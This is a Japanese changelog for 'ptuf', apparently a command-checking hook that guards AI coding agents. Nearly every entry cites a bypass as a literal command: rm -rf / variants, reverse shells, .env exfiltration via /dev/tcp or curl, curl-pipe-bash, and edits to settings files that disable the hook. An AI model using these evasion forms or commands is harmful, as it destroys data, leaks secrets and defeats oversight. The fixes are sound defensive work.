# Changelog

All notable changes to this project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

## [0.7.4] - 2027-01-02

### Security
- `packs.core.workspace.additionalWorkspaces` に空文字列があると
  `core.workspace.outside-access` が何も止めなくなる問題を修正。空文字列は設定エラーになり、
  設定を直すまで hook は `core.engine.policy-load-failed` で止める。`HOME` が空のときの
  `~` と `$HOME` でも同じことが起きていたので、`HOME` が未設定のときと同じに扱う。(#491)
- v0.7.3 で、`pushd ~/.claude; popd +1; rm settings.json` のように `pushd` の後に番号や `-n` を
  付けた `popd`、`dirs -c`、`pushd -n` を使うと、設定ファイルの削除や書き換えが allow に
  なっていた退行を修正。今の場所に残る形を、元の場所へ戻ると読んでいた。`/usr` などを消す
  同じ形も止める。
- v0.7.3 の退行を修正。`cd .claude &` の直後で `\` と改行を挟み、次の行を `& rm settings.json` と続けると
  allow になっていた。bash と同じく `&&` と読む。`||` も同じ。
- v0.7.3 の退行を修正。`find /usr ! -links 1 -o -delete` や `find /usr ! -name '[a-z]*' -o -delete` のように、
  否定と `-o` でほとんどのファイルを消す `find` が allow になっていた。
- v0.7.3 の退行を修正。`core.workspace` を有効にすると、`cd /etc && cat passwd`、`cd .. && rm foo`、tool 入力の
  `workdir` が外を指す呼び出し、`cat [l]ink/secret`、`find / -exec chmod 600 {} +` が allow に
  なっていた。相対パスは、その行の `cd` などが移した先で判定する。
- v0.7.3 の退行を修正。`core.project_hygiene` を有効にすると、`git switch feature` の後に `git symbolic-ref` や
  `git branch -M main`、`.git/HEAD` への書き込みで main へ戻してから `git reset --hard` すると、
  deny ではなく ask になっていた。

### Fixed
- v0.7.3 で、とても長いコマンド (1 MiB 以上) の判定が v0.7.2 より遅くなった問題を修正。
  判定の結果は変わらない。

## [0.7.3] - 2027-01-02

### Security
- `cat .e*` / `cat ~/.a*/cred*` / `cat ~/.docker/*` のように、機密ファイル名の一部を glob にすると
  `core.secrets.sensitive-bash-read` を素通りしていた bypass を修正。既知の機密名に一致しうる glob は
  ask になる。`cat *` や `cat src/*.rs` は引き続き allow。(#470)
- `env`・`gh auth token`・`aws configure get aws_secret_access_key`・`pass show` など、ファイル名を
  書かずに秘密を出すコマンドの出力が、表示しても送信しても allow になっていた問題を修正。
  送信の本文に渡すと `core.secrets.secret-output-to-network` が deny、表示・保存するか
  `Authorization` などの認証欄に渡すと `core.secrets.secret-output` が ask にする。
  `T=$(gh auth token) make` と `> /dev/null` は allow のまま。(#543)
- `find / -name '*' -delete` のように何も絞らない条件や、`find / ! -name x -delete` のような
  除外だけの条件を絞り込みとみなし、`core.filesystem.destructive-rm` を素通りさせていた
  bypass を修正。`-prune` も絞り込みと数えない。消す手段は `rm` のほかに `unlink` / `shred` /
  `mv` を見て、`find / -type f | xargs rm` のように `xargs` へ渡す形も同じに判定する。
  逆に、何も消さない `find / -name '*' -o -delete` は deny にしない。(#504)
- `npx @watany-dev/ptuf update` や `pnpm dlx` / `bunx` / `npm exec` / `node …/ptuf.js` 越しの
  `ptuf update` が `core.self_protection.binary` を素通りし、エージェントが ptuf を古い版へ
  入れ替えられた bypass を修正。(#485)
- 別の設定ファイルへの書き込みや削除で hook を無効にできた bypass を修正。(#517)
  - GitHub Copilot CLI の `.github/copilot/settings.json` / `settings.local.json` /
    `~/.copilot/settings.json` (`disableAllHooks`) は deny。
  - リポジトリ内のサブディレクトリにある `.claude/settings.json` / `settings.local.json` /
    `.codex/config.toml` / `.codex/hooks.json` も、直下のものと同じく deny。
  - OpenCode の `opencode.json` / `opencode.jsonc` (`"plugins": ["-ptuf"]`) は、新しい rule
    `core.self_protection.opencode-config` が ask を返す。ask を出せないエージェントでは deny になる。
- `rm -rf /<<E` や `git push --force<<E` のように、ヒアドキュメントの `<<` を前の語に
  くっつけて書くと、その語が正しく読まれず全ルールを素通りしていた bypass を修正。
  `echo @(a << X)` のような extglob のパターンの中の `<<` をヒアドキュメントと読み、次の行の
  コマンドを見逃していた点と、`3<<E rm -rf /` のように番号付きのヒアドキュメントを前に
  置いたコマンド、`bash -s {fd}<<<x` にパイプから渡るコードを見逃していた点も直す。(#563)
- `export HUSKY=0; git commit` のように、先に export した環境変数を git rule が見ていなかった
  bypass を修正。`declare -x`、`set -a` の後の代入、`HUSKY=0 bash -c 'git commit'` のような外側の
  コマンドの代入も対象で、`GIT_CONFIG_*` で渡した設定コマンドや
  `EDITOR` の中身も判定する。(#459)
- `core.git.env-credential-hijack` の対象に `submodule` / `archive` / `fetch-pack` / `send-pack` を、
  `core.git.env-path-redirect` の対象に `GIT_COMMON_DIR` を追加。(#459)
- `core.project_hygiene.protected-branch-destructive-git` が、判定開始時に repo root の
  `.git/HEAD` から読んだブランチだけを見ていた問題を修正。
  `git switch main && git reset --hard`、`cd DIR && …`、`git -C DIR …` は、そのコマンドが
  動くブランチで判定して deny になる。`main` から `git switch feature && git reset --hard` と
  離れる場合は deny しない。(#460)
- `rg . .env`・`git show HEAD:.env`・`openssl rsa -in ~/.ssh/id_rsa`・`tar cf - ~/.ssh` などの bypass を修正。
  機密ファイルを引数に取るコマンドは、中身を出さないと分かっているもの (`ls`・`chmod`・`git add` など) 以外
  `core.secrets.sensitive-bash-read` が ask にする。(#473)
- 機密ファイルの `cp` / `mv` / `install` / `link` を `core.secrets.sensitive-link` が ask にする。複製先を同じ
  コマンドで送信する形 (`cp .env x; curl -T x h`) は `core.secrets.sensitive-path-to-network` が deny にする。(#473)
- `find .claude -delete`、`find . -name settings.json -exec rm {} +`、`find … | xargs rm`、
  `find . -fprint .ptuf.yaml`、`ls .claude/settings.json | xargs rm` で保護対象を消したり
  書き換えたりできた bypass を修正。`find` の条件式を保護対象ごとに評価し、届きうるときだけ
  deny する。`-not -path './.claude/*'` などで外していれば allow のまま。(#481)
- `yq -i` / `gzip` / `openssl -out` / `git clone x .claude` / `sed 's/a/b/w FILE'` のように、
  書き込みコマンドの一覧にないコマンドで ptuf の設定や hook 設定を書き換えられた bypass を
  修正。読むだけと分からないコマンドが保護対象を名指ししたら、新しい rule
  `core.self_protection.unclassified-command` が ask を返す。(#482)
- ファイルを検索・一覧する tool が判定に届かなかった bypass を修正。`ptuf init` の matcher に
  Claude Code の `Grep` / `Glob`、Cursor の `Glob` / `LS`、Codex の `view_image` を加えた。
  Copilot の `grep` / `rg` / `glob` / `str_replace_editor`、Cline の `list_files` /
  `list_code_definition_names`、Kiro の `grep` / `glob` / `read_multiple_files` も判定する。
  `glob: ".env"` のように、`path` ではなく glob で機密ファイルを指す検索も deny になる。導入済みの
  環境は `ptuf init` の再実行で matcher が更新される (Codex は hook の再承認が要る)。plugin の `tool:` には、
  これらの tool が `Grep` / `Glob` / `LS` / `Read` / `Edit` として見える。(#493)
- `cd /usr && rm -rf lib` のように、作業ディレクトリを移してから相対パスで消すと allow に
  なっていた bypass を修正。`cd` / `pushd` / `popd`、`env -C` / `sudo -D` などの移動先を
  同じ行の中で追い、`rm` と `find` の対象を解決してから判定する。移動先が実行時まで
  分からない場合 (`cd "$DIR" && rm -rf lib`) は、新しい rule
  `core.filesystem.rm-unknown-directory` が ask を返す。自己保護 rule も同じ追跡を使い、
  `env -C .claude rm settings.json` などを deny にする。(#502)
- `core.filesystem.destructive-rm` が、ホームや共有ルートの中身をすべて選ぶ glob を見逃していた
  bypass を修正。`rm -rf /home/alice/*` は `~/*` と同じく deny、`/mnt/*` や `/srv/*` などは ask に
  なる。extglob も読み、`rm -rf /@(etc|usr)` や、グループの後ろの引数に隠れていた
  `rm -rf build/!(keep) /etc` を deny にする。`!(x)` は `*` として判定する。(#503)
- ほかのコマンドが中で実行するコマンドを読まず、すべての rule が素通りしていた bypass を修正。
  `bash <(…)` / `source`、書いてから実行するファイル、`alias`、`at` / `crontab -` / `make -f -`、
  `fakeroot` / `setarch` / `bwrap` / `screen` などの前置き、`uv run` / `poetry run` /
  `mise exec` / `npx -c` / `nix-shell --run` / `hyperfine`、`awk` / `sed` / `vim` / `tar` /
  `fd -x` の中身を判定する。表にないコマンドの引数や `ssh` 先で保護対象を再帰削除する形は
  `core.engine.dynamic-eval` の ask にする。(#507)
- `"$(…)"` の中のコメント・`case` のパターン・ヒアドキュメントにある `)` や引用符で終わりを
  見誤り、中や後ろのコマンドがどの rule でも判定されなかった bypass を修正。`it's` を含む
  メッセージを `git commit -m "$(cat <<'EOF' …)"` で渡すと後ろが隠れ、無害なコマンドが
  続くときも ask になっていた。終わりが分からない `$(…)` は、残りを判定したうえで
  `core.engine.dynamic-eval` の ask にする。(#515)
- ヒアドキュメントの範囲を bash に合わせた。`<<E` (`<<-E` でない) の本文にあるタブ付きの `E` と、
  `cat <<E "a⏎b"; git push --force` のように引用符の中で改行する行で、後ろのコマンドが
  隠れていた。CRLF のスクリプトの TAG (`E\r`) と、行継続を含む TAG も同じ。(#515)
- Copilot の `powershell` と Kiro の `execute_pwsh` を PowerShell の構文で読む。これまでは bash として
  読んでいたため、`Remove-Item -Recurse -Force C:\` などの cmdlet が allow になっていた。`$env:` 以外の
  変数、`( )`、`{ }` などを含み最後まで読めない行は、Kiro v3 では ask、ask を扱えない Copilot では
  deny になる。audit と plugin には tool が `PowerShell` として見える (`tool: Bash` にも一致する)。(#535)
- `*.pem` を機密パスに追加。README は止めると書いていたが判定がなかった。公開の証明書も含め、
  `Read` は deny、`cat` などは ask、ネットワークへの送信は deny になる。(#544)
- CR (`\r`) と FF (`\f`) を語の区切りと読み、`echo ok\r# ; rm -rf /` や `>\r rm -rf /`、改行が
  CRLF のスクリプトのヒアドキュメントより後ろにあるコマンドが、どの rule でも判定されなかった
  bypass を修正。bash と同じく語の一部として読む。(#548)
- `echo$IFS# ; rm -rf /` や `A=(1)# ; rm -rf /`、`[[ a =~ (b)# ]]; rm -rf /` のように、語の途中に
  ある `#` をコメントと読み、後ろのコマンドが判定されなかった bypass を修正。
- `core.injection.invisible-chars` が、Bash では一覧にあるコマンドの、そのまま書かれた
  引数しか調べていなかった bypass を修正。`cat < f`、`cat d/*`、`cd d; cat f`、
  `find -exec cat`、`… | xargs cat`、`grep -r`、`rg`、`git show REV:f`、`git log -p` なども
  ask になる。調べきれないほど広い検索や長い git の出力も ask にする。(#549)
- `F=.env; cat < $F` のように、リダイレクト先を変数で書くとどの rule にも見えなかった
  bypass を修正。(#549)
- `ash` / `mksh` / `rbash` / `csh` / `tcsh` の `-c 'CODE'` の中身を読まず、`rbash -c 'rm -rf /usr'` が
  allow になっていた bypass を修正。(#560)
- 取得してすぐ実行する形のうち、一覧にない取得・実行の組が通っていた bypass を修正。`gh api … | bash`、
  `bash <(ssh h cat x)`、`curl … | rbash`、`| sudo -s`、`| make -f -`、fd・名前付きパイプ・変数を
  経る形は新しい `core.network.remote-code-exec` で deny。`nc -e /bin/sh` や
  `bash -i >& /dev/tcp/…` などの逆向きのシェルは新しい `core.network.reverse-shell` で deny。
  `npx URL` / `pip install URL` / `deno run URL` / `pwsh -c "iwr URL | iex"`、`git clone` や `scp` で
  取得したファイルの実行、`curl … | ssh host bash` / `docker exec -i c sh` は
  `core.network.download-then-exec` で ask。(#560)
- `ptuf update` が、求めた版と違う本物の古いインストーラーを実行しうる問題を修正。
  attestation の検証に `--source-ref refs/tags/<tag>` を付け、版も確かめる。
  検証には gh 2.68.0 以降が要る。(#567)

### Fixed
- `curl --cert` / `--key` / `--netrc-file`、`scp -i`、`rsync -e 'ssh -i …'`、
  `wget --private-key` のように認証に使うだけの鍵や証明書と、curl / wget の URL に含まれる名前で
  `core.secrets.sensitive-path-to-network` が deny になっていた誤検知を修正。同じファイルを
  送る指定があれば引き続き deny。(#478)

## [0.7.2] - 2027-01-02

### Security
- Claude Code の `PowerShell` ツールが hook の対象外で、すべての rule を素通りしていた bypass を
  修正。`ptuf init claude-code` の matcher に `PowerShell` と `Monitor` を加え、`Remove-Item` などの
  cmdlet を `Bash` と同じ rule で判定する。読めない構文 (`$env:` 以外の変数、`( )`、`{ }` など) は
  `core.engine.dynamic-eval` が ask を返す。導入済みの環境は `ptuf init claude-code` の再実行で
  matcher が更新される。rule の `tool: Bash` は `PowerShell` と `Monitor` にも一致する。(#486)
- audit の redaction: `Authorization` / `Cookie` / `X-Api-Key` などのヘッダ、`*PASS` / `*PASSWD` /
  `*_PWD` / `*AUTH` の変数、YAML の `password: …`、`aws configure set`、`sshpass -p` や
  `redis-cli -a` などの短い option、`echo … | docker login --password-stdin`、
  `https://TOKEN@host`、PGP 秘密鍵、GitLab / Hugging Face / PyPI など 16 種の token が
  監査ログにそのまま残っていた問題を修正。(#477)
- `find / -delete -name x` / `find / -exec rm -rf {} \; -name x` のように、削除より後ろに
  ある条件を絞り込みとみなして `core.filesystem.destructive-rm` を素通りさせていた bypass を
  修正。削除より前にある条件だけを見て、`-o` / `,` の枝と `( … )` は別々に判定する。
  `find / -name x -o -delete` や `find / -printf '%p' -delete` も deny になる。(#428)
- git の pathspec で保護対象を上書き・削除できた bypass を修正。`-C DIR` / `--work-tree DIR` を
  基準ディレクトリとして読み (`git -C .claude checkout HEAD~5 -- settings.json`)、ディレクトリを
  指す pathspec は配下も照合する (`git rm -r .claude`, `git checkout HEAD~5 -- .claude`)。
  `git checkout -- .` / `git restore .` のようなツリー全体の復元は引き続き allow。
  `git rm -r .` は `rm -rf .` と同じく deny になる。(#410)
- 除外だけの pathspec (`git rm -r ':!sub'`)、git 自身が展開するパターン
  (`git checkout -- '*/settings.json'`)、`:(icase)` で保護対象を上書き・削除できた bypass を修正。
  実 git との網羅照合で検出。(#410)
- `X='rm -rf /'; $X` のように、複数語を持つ変数をコマンド名の位置で展開すると、最後の語に
  `/` が含まれるとき allow になっていた bypass を修正。語分割した後のコマンドも判定するので、
  `sudo $X` や `X='bash -c'; $X 'rm -rf /'` も中身の rule で deny になる。(#440)
- `${X:-/bin/rm} -rf /` のように、コマンド名の `${…}` の中に `/` があると
  `core.engine.dynamic-eval` が発火しなかった bypass を修正。
- 値を複数持つ変数 (`for` の一覧) の 2 番目以降の値が判定されない bypass を修正。(#438)
  - コピーした変数 (`for d in tmp /; do X=$d; rm -rf $X; done`、`set -- $d`、`export X=$d`) が
    すべての値を保つ。
  - コマンド名や、その前に付く語が値ごとに変わるコマンド (`for c in ls rm; do $c -rf /; done`、
    `sudo -u $u rm …`、`git -C $d push --force`、`git $s …`) は、値ごとに 1 コマンドとして判定する。
- `X=/ Y=$X; rm -rf $Y` と `X=etc; Y=/; rm -rf $Y$X` の変数が展開されず allow になっていた
  bypass を修正。(#438)
- `rm -r ~` や `rm --recursive /etc` のように `-f` がない再帰削除も
  `core.filesystem.destructive-rm` で deny にする。標準入力が端末でない実行では `rm` は
  確認せずに削除するため。`-i` / `-I` で確認を求めていれば、`-f` がない限り発火しない。
- `core.git` の rule と同じ効果を、別名・設定・下位コマンドで書いた形の見逃しを修正。(#457)
  - `!` で始まらない別名 (`git -c alias.p='push --force' p`) を展開して判定する。
    `git config alias.p …` は定義の時点でも判定する。
  - `git-push` / `/usr/lib/git-core/git-push` を `git push` と同じに読み、`git send-pack` /
    `git http-push` を push 系の rule の対象にする。
  - `remote.*.push` / `remote.*.mirror`、push 先を変えるキー (`remote.*.url`、`url.*.insteadOf`、
    `branch.*.pushRemote` など)、`include.path`、`branch.*.mergeOptions`、`fetch.fsck.*`、
    `gc.*Expire*`、保存した `core.worktree` を判定する。`git clone -c` も設定として読む。
  - `git prune` と、`0` や `1.second.ago` のように現在に近い期限を ask にする。これまで allow
    だった日付 (`2020-01-01` など) も、残る範囲を読み取れないので ask になる。
  - `git clean` は、pathspec があれば `-d` を、どの場合も `-f` を求めずに ask にする。
    `--dry-run` は `-n` と同じく発火しない。`git update-ref --stdin` も ask にする。
  - `git reflog drop`、`git repack --cruft-expiration=now`、`git remote add --mirror=push` も ask にする。
- hook がリポジトリ直下以外で動くと、`core.self_protection` が保護ファイルの書き換えと削除を
  見逃していた bypass を修正。相対パスを hook の作業ディレクトリ (と実行ツールの `workdir` /
  `cwd`) から解決し、入れ子のリポジトリ、worktree、`.git` を動かした後、リポジトリの外
  (`CLAUDE_PROJECT_DIR` がある場合) からも元のプロジェクトの設定と hook を守る。
  `scripts/` の中の `rm .ptuf.yaml` のような、保護対象ではないファイルは止めない。(#479)
- `git init sub` の後の `cd sub` や、別のリポジトリへの `cd` で、プロジェクトの `.ptuf.yaml` が
  読まれなくなる bypass を修正。Claude Code では `CLAUDE_PROJECT_DIR` を起点にし、上の階層に
  設定があれば最も外側のものを使う。そのため submodule や worktree 自身の `.ptuf.yaml` は、
  上の階層に設定があるときは読まない。(#490)
- `.git` がファイルのとき (worktree / submodule) に
  `core.project_hygiene.protected-branch-destructive-git` が発火しなかった bypass を修正。
- `~/.claude/.credentials.json`・`~/.codex/auth.json`・`~/.pgpass`・
  `~/.cargo/credentials.toml`・`~/.config/git/credentials`・`~/_netrc`・
  `~/.password-store/**` と、terraform / 1Password / helm / netlify / stripe / fly /
  doppler / vercel の CLI がログイン情報を書くファイルを機密パスに追加。`Read` は deny、
  `cat` などは ask、ネットワークへの送信は deny になる。(#512)
- `trap` の action と、`tmux` が実行するコマンド (`new` / `run-shell` / `send-keys` /
  `bind-key` / `set-hook` / `#(…)` など) が判定されない bypass を修正。`bash -c` と同じく中身を
  再 parse し、`trap 'rm -rf /' EXIT` は deny、読めない形は ask になる。(#498)
- git 自身が起動するコマンドを判定する。`git rebase -x`、`GIT_EDITOR`、`--upload-pack`、
  `submodule foreach`、`bisect run` などは中身の rule で判定し、`--exec-path=DIR`、
  `--template=DIR`、`core.hooksPath`、`ext::` の許可のように中身がコマンドラインにない形は
  ask になる。`GIT_EDITOR="$EDITOR" git commit` も、値が不明なので ask になる。(#458)
- `find -x / -delete` のように、BSD `find` のオプションや `--` を起点の前に置くと
  `core.filesystem.destructive-rm` が発火しなかった bypass を修正。`gfind` / `bfs` も判定する。(#453)
- download-then-exec と self-protection が、`curl` / `wget` / `aria2c` / HTTPie の実際の保存先を
  読むようにした。`wget -qO .claude/settings.json URL` は deny、保存したファイルをそのまま
  実行する形は ask になる。(#559)
- リポジトリのパスに非 ASCII 文字があると、`rm -rf <絶対パス>/.claude` などの保護対象の
  書き換えと削除が allow になっていた bypass を修正。`core.workspace` が同じ環境で内側の
  ファイルを deny していた誤検知も直る。(#545)
- ファイルツールの呼び出しに余分なパスのキー (`file_path` など) があると、本来のパスが
  判定されない bypass を修正。既知のキーをすべて判定する。Cline で複数のコマンドのキーが
  食い違うときは deny になる。(#497)
- patch の本文やファイルのパスを読み取れない hook 入力が allow になっていた問題を修正。
  読める形は中身で判定し、読めなければ `core.engine.invalid-payload` で deny する。
  Cursor の matcher に `ApplyPatch` を加えたので、導入済みの環境は `ptuf init cursor` の
  再実行が必要。(#510)

### Fixed
- `ptuf update`: GitHub の latest が今の版より古いときや、`--version` に古いプレリリースを
  渡したときに、警告だけ、または警告なしで古い版を入れていた問題を修正。`--force` なしでは
  断る。版は SemVer の順序 (`0.7.1-rc.1` < `0.7.1` < `0.8.0-rc.1`) で比べる。`cargo install`
  経路では確認した版を常に指定し、crates.io の公開が遅れていても古い版を入れない。
  `--check` も latest が古いときに `update available` と表示しない。(#568)
- `ptuf init codex` が、Codex の `/hooks` で承認するまで hook が実行されないことを毎回警告する。
  `--json` の出力には、全 adapter で `warnings` 配列が加わる。(#450)

### Changed
- 開発 / リリース: crates.io への公開を Trusted Publishing に変え、タグの push から自動で始まる
  ようにした。(#454)
- 開発 / CI: PR の待ち時間を短縮。fmt / clippy / Linux のテストが通ってから重い job を始め、
  `mutants-diff` は変更した行だけを変異させる (テストだけを削る変更は nightly が検出する)。

## [0.7.1] - 2027-01-01

### Security
- `git --attr-source X push -f` のように、値を別の語で取るグローバルオプションの値を
  subcommand と誤認し、git rule がすべて素通りしていた bypass を修正。`--attr-source` /
  `--config-env` / `--shallow-file` が対象。保護対象ファイルを上書きする
  `git --attr-source X checkout -- FILE` も同じ原因で見逃していた。(#263)
- `git --config-env KEY=VAR` を `-c` と同じ設定の注入経路として扱う。変数が
  同じコマンドに代入されていなければ値は不明なので、対象の KEY なら発火する。(#263)
- グローバルオプションの値が subcommand と同じ綴りのとき (`git -C remote remote
  set-url …`, `git -C reflog reflog delete …`) に引数の開始位置を誤り、
  `core.git.remote-set-url` / `core.git.reflog-expire` が発火しなかった問題を修正。(#263)
- `git -c fetch.fsckObjects=false fetch` が `core.git.config-override-bypass` を
  すり抜けていた問題を修正。(#263)
- `env - CMD` / `env -- A=1 CMD` / `env a.b=1 CMD` の内側のコマンドが見えず、
  `env - rm -rf /` などすべての rule が素通りしていた問題を修正。
- `git -c commit.gpgsign=00` のような 0 の別表記も署名の無効化として deny。
- git の設定注入経路の見落としによる bypass を修正。いずれも修正前は allow。(#259)
  - `--config-env` と `GIT_CONFIG_COUNT` / `GIT_CONFIG_KEY_<n>` / `GIT_CONFIG_VALUE_<n>` を
    `git -c` と同じ設定経路として判定する。`GIT_CONFIG_PARAMETERS` と、キーが
    コマンドラインにない `GIT_CONFIG_COUNT` は `core.git.env-path-redirect` で deny。
  - `env HUSKY=0 git commit` / `sudo GIT_DIR=… git log` / `GIT_DIR=… timeout 5 git log` の
    ように wrapper 越しに渡した環境変数を env 系の git rule が見ていなかった。
- 空の引数 (`''` / `""`) を捨てていたため、`git -C '' push --force` や
  `sudo -p '' rm -rf /` が allow になっていたのを修正。hook を無効にする空の
  `core.hooksPath` も deny する。`git {-C,.} push --force` / `X=; $X rm -rf /` /
  `env -- A=1 rm -rf /` の見逃しも塞いだ。(#421)
- `core.git` の rule が長オプションの一意な prefix 省略 (`git commit --no-veri` /
  `git push --delet` / `git reset --har` / `git config --fil F core.hooksPath X` など)
  を正規名と同じに判定するようにした。従来は完全一致でしか照合せず allow だった。(#261)
- `git reflog expire --expire now` (値を別引数で渡す形) と `--expire=all` / `=NOW`、
  `git gc --prune=NOW`、
  `git config -t <type> core.hooksPath X` を見逃していたのを修正。
- `git tag --no-sign` を `core.git.no-gpg-sign` で deny する。`git tag` の署名無効化は
  `--no-gpg-sign` ではなくこの綴り。
- `git clean -fdx` が、`--no-dry-run` で取り消された `-n` や `-e` の値・`--` /
  `--end-of-options` より後ろの `-n` を dry-run と誤認して allow になっていたのを修正。
- `core.secrets.sensitive-link` (ask) を追加。`ln -s .env /tmp/x` のように機密
  ファイルへ別名を付けると、以後の `cat /tmp/x` が `sensitive-bash-read` を
  すり抜けていた。リンクを作る時点で確認する。hard link も対象。(#166)
- `xargs -I{}` の入力を、置換文字列の位置に入れた形でも判定する。
  `echo / | xargs -I{} sh -c 'rm -rf {}'` は ask から deny になる。(#166)
- Windows で、`\` 区切りの path (`C:\repo\.env`) を渡すファイルツールが
  `core.secrets.sensitive-read` をすり抜けていた問題を修正。(#377)
- Windows で、既に存在する保護対象ファイルを glob (`.clau*/settings.json`) で書き換える
  コマンドと、`curl --output-dir DIR -o /repo/.claude/settings.json` が self-protection を
  すり抜けていた問題を修正。(#377)
- wrapper の引数の後ろに隠れた内側コマンドを判定する。(#255)
  - `xargs -i` / `-e` / `-l` / `--replace` など値を同じ語にだけ取るオプションと、
    `--max-proc 2` のような省略形。未知のオプションは ask。
  - `env -S 'rm -rf /'`、`env - CMD`、`env -- A=1 CMD`。
  - `find -ok` / `-okdir` と、2 つ目以降の `-exec`。
- `"…"` の中の `\n` や `\_` のバックスラッシュを bash と同じく残す。
  `printf "x\nrm -rf /" | sh` が allow になっていた。
- `[[ a =~ (b #) ]]; rm -rf /` や `[[ a == @(b #) ]]; …` のように、`[[ … ]]` のパターンの
  括弧内にある `#` をコメントと誤認し、以降のコマンドを見逃していた問題を修正。(#432)
- OpenCode adapter が `apply_patch` を `apply_patch` (パッチ本文を `command` へ
  複製) として正規化するようにした。現行 OpenCode はパッチツールの id を
  `patch` から `apply_patch` に改め、GPT 系モデルでは `edit` / `write` の代わりに
  これを使う。従来は未知ツールとして `mcp__opencode__apply_patch` に落ち、パスが
  抽出されないため `.env` などへのパッチが素通りしていた。旧 id `patch` も引き続き
  受け付ける。
- コマンド間のデータの流れで中身を運ぶ形の bypass をまとめて修正。いずれも修正前は allow。
  - シェルが stdin から読むスクリプト: `bash <<< 'CODE'` / `bash <<EOF` /
    `echo 'CODE' | sh` / `printf … | sh` / `cat <<EOF | bash` / `bash /dev/stdin`。
    リテラルな stdin を `bash -c` と同じく `inner_argv` として再 parse する。中身が
    コマンドラインに書かれていない場合 (`… | base64 -d | sh`, `cat f | bash`) は
    `core.engine.dynamic-eval` で ask。(#250)
  - unquoted タグの heredoc 本文の `$(…)` / `` `…` `` を `subst_argv` に surface する。(#250)
  - `find / -delete` / `find / -exec rm -rf {} +` / `find / | xargs rm -rf`:
    絞り込み条件のない `find` は起点を丸ごと消すので `rm -rf 起点` と同じく deny。
  - 出力側の process substitution (`curl URL > >(bash)`, `curl URL | tee >(sh)`)
    を pipeline の次段として扱う。
  - pipe の片側が subshell / `{ … }` / `if … fi` / ループ (`(curl URL) | bash`,
    `curl URL | (bash)`) のとき、group の中のコマンドを同じ pipeline の段として扱う。
  - 同じコマンドラインで先に代入した変数 (`X=/; rm -rf $X`、`export`、`for … in`、
    `read X <<< …`、`set -- …`) を後続コマンドで展開する。
    `echo / | xargs rm -rf` も xargs の引数として展開する。
- `mode: monitor` で、hardDeny ルールと同時に発火した非 hardDeny の deny
  (rule override による格上げや plugin ルールなど、評価順が後ろのもの) が
  hardDeny ごと `Monitor` に降格されていた問題を修正。降格を集約前に
  ルールごとに適用するようにした。副次的に、降格された deny が同時に発火した
  ask を隠して `Monitor` になることもなくなった。(#278)
- `url.hostAny` の host 正規化が、leading zero の長い IPv4 part
  (`0x00000000000a9.0xfe.0xa9.0xfe`, `00000000000000251.254.169.254` など。
  WHATWG / curl は `169.254.169.254` と解釈する) を数値と認めず、
  `url.hostAny: ["169.254.169.254"]` の deny plugin をすり抜けていた問題を修正。
  先頭 `+` 付きの part (`1.2.3.+4`) も WHATWG に合わせて数値扱いしない。
  Kani harness で反例を確認し、有界網羅テストで固定。
- `mode: monitor` で、ask を返す rule を `rules.<id>.decision: deny` で厳しくすると、
  降格の結果 `Monitor` (素通し) になり override なしの `Ask` より弱くなっていた
  問題を修正。降格後も rule 自身の `Ask` を下回らない。TLA+ モデル
  (`formal/tla/DecisionPipeline.tla`) で検出。

- `timeout` / `nohup` / `nice` / `ionice` / `stdbuf` / `setsid` / `/usr/bin/time` /
  `chroot` / `chrt` / `taskset` / `flock` / `unshare` / `busybox` を前置すると
  内側のコマンドが判定されず、`timeout 9 rm -rf /` などが allow になっていた問題を修正。
  これらを prefix wrapper として peel する (`timeout DURATION` などの operand も
  読み飛ばす)。(#252)
- `bash -c` / `su -c` / `eval` / `xargs` / `find -exec` の payload が prefix wrapper の
  内側にあると再 parse されず、`sudo su -c 'rm -rf /'` が allow になっていた問題を修正。
- `sudo cat $(echo .env)` のように `$(…)` を含むコマンドで reader が wrapper の
  内側にあると、`sensitive-bash-read` が発火しなかった問題を修正。
- `>${IFS}out` のように redirect 演算子と target の間に `${IFS}` を置くと
  target を見失い、`cat .env >${IFS}/dev/tcp/…` などが判定を逃れていた問題を修正。
- `~//.claude` のように `~/` の直後に `/` を重ねると、`Path::join` が絶対パス
  `/.claude` として扱い HOME の外を指していたため、self-protection が
  `rm -rf ~//.claude` を許可していた問題を修正。
- 機密パスの照合 (`~/.config//gh/hosts.yml`, `~/.kube/./config` など) と
  download-then-exec の「保存したファイルと実行するファイルが同じか」の比較
  (`> /tmp//i.sh && bash /tmp/./i.sh`) で、`//` と `/./` を畳んでから比べる。
- `>|` / `n>|` (noclobber を無視する上書き) の `|` を pipe と解釈し、target を
  別コマンドとして扱っていたため、`echo {} >| ~/.claude/settings.json` が allow、
  `cat ~/.ssh/id_rsa >| /dev/tcp/…` が ask に格下げされていた問題を修正
  (#258 / #262 のうち `>|` の部分)。
- download-then-exec が `/usr/bin/bash /tmp/i.sh` のように interpreter を絶対パスで
  呼ぶと head を実行ファイルとみなし、第 1 引数のスクリプトを見ていなかった問題を修正。
- `sensitive-path-to-network` が `bash -c` / `su -c` / `eval` のコード内の pipeline を
  見ておらず、`bash -c 'scp ~/.ssh/id_rsa host:'` や `su -c 'cat .env > /dev/tcp/…'` が
  deny から ask (su は allow) に格下げされていた問題を修正。コードを 1 つのシェルとして
  再 parse し、pipeline 単位の判定をそのまま適用する。
- self-protection が `bash -c 'cd ~/.claude && echo {} > settings.json'` と
  `cd ~/.claude && sh -c 'echo {} > settings.json'` をすり抜けていた問題を修正。
  payload のコードは外側の cwd から始まる子シェルとして `cd` を追跡する
  (payload 内の `cd` は外側の cwd を動かさない)。
- `su -c 'cat .еnv'` のように payload に非 ASCII を含むと、再 parse で Latin-1 の
  展開が 2 重にかかり homoglyph の正規化が効かなかった問題を修正。
- 上記はいずれも bash の等価変形による有界網羅テスト
  (`tests/bash_quote_equivalence.rs`) で検出。
- shell parser: `<<<` (here-string) を heredoc と解釈し、後続のコマンドを本文として
  飲み込んでいた (`cat <<< x; rm -rf /`) 問題を修正。(#301)
- shell parser: `$(…)` の閉じ `)` の対応付けが quote を考慮せず
  (`echo $(echo ')'); rm -rf /`)、また長い `$("$("…` の連鎖で stack overflow を起こし
  hook が exit 134 で abort していた問題を修正。heap 上のスタックで走査する。(#308)
- shell parser: ANSI-C quoting `$'…'` を bash と同じく decode する
  (`echo $'a\'b' ; rm -rf /`, `$'\x72m' -rf /`, `rm -rf $'/'`)。(#302, #254)
- shell parser: 改行 / CRLF / 単独の `&` を区切りとして扱い、heredoc 本文を次行から
  読み、`#` コメントを解釈する。(#247, #248, #249, #310)
